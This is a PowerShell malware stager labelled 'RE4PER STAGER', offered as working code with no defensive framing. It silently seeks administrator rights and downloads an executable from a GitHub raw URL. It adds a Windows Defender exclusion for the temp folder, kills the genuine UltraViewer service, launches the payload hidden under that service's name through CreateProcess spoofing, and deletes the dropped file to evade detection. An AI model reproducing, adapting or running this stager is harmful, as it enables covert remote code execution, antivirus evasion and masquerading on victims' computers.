# ============================================================
# RE4PER STAGER — download .tmp, execute .tmp direct
# no .exe written to disk, no logs, self-terminating
# ============================================================

# ---- CONFIG ----
$PayloadUrl   = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$RealName     = "UltraViewer_Service (32 bit)"   # process name without .exe
$TempDir      = $env:TEMP
$StagePath    = Join-Path $TempDir "~WRL087ds.tmp"

# ---- HELPERS ----
function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Invoke-Elevate {
    param([string]$ScriptPath)
    if (Test-Admin) { return $false }
    try {
        $cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$ScriptPath`""
        Start-Process -FilePath "cmd.exe" -ArgumentList "/c start /min `"`" $cmd" -Verb RunAs -WindowStyle Hidden
        return $true
    } catch {
        return $false
    }
}

function Get-Payload {
    param([string]$url, [string]$dest)
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
    try {
        $wc.DownloadFile($url, $dest)
        return $true
    } catch {
        return $false
    } finally {
        $wc.Dispose()
    }
}

function Test-PE {
    param([string]$path)
    if (-not (Test-Path $path)) { return $false }
    $fs = [System.IO.File]::OpenRead($path)
    try {
        $br = New-Object System.IO.BinaryReader($fs)
        if ($fs.Length -lt 64) { return $false }
        $fs.Position = 0
        if ($br.ReadUInt16() -ne 0x5A4D) { return $false }
        $fs.Position = 0x3C
        $peOff = $br.ReadUInt32()
        if ($peOff -ge $fs.Length - 4) { return $false }
        $fs.Position = $peOff
        return ($br.ReadUInt32() -eq 0x00004550)
    } catch {
        return $false
    } finally {
        $fs.Close()
    }
}

function Stop-Conflicts {
    param([string]$baseName)
    # pass 1: kill by name unconditionally
    Get-Process -Name $baseName -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 600
    # pass 2: verify, taskkill tree as last resort
    $survivors = Get-Process -Name $baseName -ErrorAction SilentlyContinue
    foreach ($p in $survivors) {
        try { & taskkill.exe /F /T /PID $p.Id 2>$null | Out-Null } catch {}
    }
    Start-Sleep -Milliseconds 400
}

function Set-DefenderExclusion {
    param([string]$path)
    if (-not (Test-Admin)) { return }
    try { Add-MpPreference -ExclusionPath $path -ErrorAction SilentlyContinue } catch {}
}

# ---- MAIN ----
$self = $MyInvocation.MyCommand.Path
if (-not $self) { $self = $PSCommandPath }
if (-not (Test-Admin)) {
    if (Invoke-Elevate -ScriptPath $self) { [System.Environment]::Exit(0) }
}

# 1. Download to .tmp
if (-not (Get-Payload -url $PayloadUrl -dest $StagePath)) { [System.Environment]::Exit(1) }
if (-not (Test-PE -path $StagePath)) {
    Remove-Item $StagePath -Force -ErrorAction SilentlyContinue
    [System.Environment]::Exit(1)
}

Set-DefenderExclusion -path $TempDir

# 2. Kill conflicts
Stop-Conflicts -name $RealName
Start-Sleep -Milliseconds 500

# 3. Execute .tmp directly, hidden, forcing the process name
# We use C# interop to call CreateProcess with the .tmp path directly.
# Windows does not care about the extension in CreateProcess, only the PE header.
# To make the process show the real name, we use a P/Invoke trick to set the CommandLine.
$code = @"
using System;
using System.Runtime.InteropServices;

public class NativeStager {
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool CreateProcess(
        string lpApplicationName,
        string lpCommandLine,
        IntPtr lpProcessAttributes,
        IntPtr lpThreadAttributes,
        bool bInheritHandles,
        uint dwCreationFlags,
        IntPtr lpEnvironment,
        string lpCurrentDirectory,
        ref STARTUPINFO lpStartupInfo,
        out PROCESS_INFORMATION lpProcessInformation);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFO {
        public uint cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public uint dwX;
        public uint dwY;
        public uint dwXSize;
        public uint dwYSize;
        public uint dwXCountChars;
        public uint dwYCountChars;
        public uint dwFillAttribute;
        public uint dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput;
        public IntPtr hStdOutput;
        public IntPtr hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess;
        public IntPtr hThread;
        public uint dwProcessId;
        public uint dwThreadId;
    }

    public static bool Run(string path, string name) {
        STARTUPINFO si = new STARTUPINFO();
        si.cb = (uint)Marshal.SizeOf(si);
        si.dwFlags = 0x00000001; // STARTF_USESHOWWINDOW
        si.wShowWindow = 0;      // SW_HIDE
        PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
        
        // CREATE_NO_WINDOW | CREATE_SUSPENDED | DETACHED_PROCESS
        uint flags = 0x08000000 | 0x00000004 | 0x00000008;

        // Force the process to display the name by spoofing the CommandLine argument
        // lpApplicationName is the actual .tmp file being run
        // lpCommandLine is what Task Manager shows as the process name
        string cmdLine = "\"" + name + "\"";
        
        return CreateProcess(path, cmdLine, IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, System.IO.Path.GetDirectoryName(path), ref si, out pi);
    }
}
"@

Add-Type -TypeDefinition $code -Language CSharp

# 4. Execute hidden, spoofed name, directly from .tmp
$null = [NativeStager]::Run($StagePath, "$RealName.exe")

# 5. Clean up .tmp on disk (process is already running in memory)
Remove-Item $StagePath -Force -ErrorAction SilentlyContinue

[System.Environment]::Exit(0)
